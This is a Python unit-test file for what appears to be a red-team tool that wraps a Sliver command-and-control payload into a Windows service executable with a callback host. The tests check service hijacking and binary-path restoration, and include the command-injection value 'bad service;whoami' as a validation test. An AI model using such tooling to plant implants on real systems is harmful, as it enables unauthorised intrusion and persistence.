import os
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch

import gen_service_exe


class ServiceExeTests(unittest.TestCase):
    def test_template_is_service_aware_and_restores_only_binpath(self):
        template = Path(gen_service_exe.__file__).with_name("runner_src") / "service_runner.go"
        source = template.read_text(encoding="utf-8")
        self.assertIn("svc.Run(serviceName", source)
        self.assertIn("windows.SERVICE_NO_CHANGE", source)
        self.assertIn("--service-child", source)
        self.assertIn("restoreFromBackup", source)
        self.assertNotIn("UpdateConfig", source)

    def test_generator_builds_pe_locally(self):
        with tempfile.TemporaryDirectory() as tmp:
            payload = Path(tmp) / "payload.enc"
            payload.write_text("ZAA=", encoding="ascii")
            output = Path(tmp) / "service.exe"
            args = gen_service_exe.parse_args([
                "--service", "TestService",
                "--lhost", "192.0.2.20",
                "--output", str(output),
            ])
            with patch("gen_service_exe.SliverOrchestrator") as orchestrator:
                orchestrator.return_value.generate_or_reuse.return_value = (
                    payload, "a" * 64, "killshot-test", False,
                )
                generated, session = gen_service_exe.generate(args)
            self.assertEqual(generated, output)
            self.assertEqual(session, "killshot-test")
            self.assertEqual(output.read_bytes()[:2], b"MZ")
            self.assertEqual(output.stat().st_mode & 0o777, 0o600)

    def test_invalid_service_name_is_rejected_before_generation(self):
        args = gen_service_exe.parse_args([
            "--service", "bad service;whoami",
            "--lhost", "192.0.2.20",
        ])
        with patch("gen_service_exe.SliverOrchestrator") as orchestrator:
            with self.assertRaisesRegex(Exception, "service name"):
                gen_service_exe.generate(args)
            orchestrator.assert_not_called()


if __name__ == "__main__":
    unittest.main()
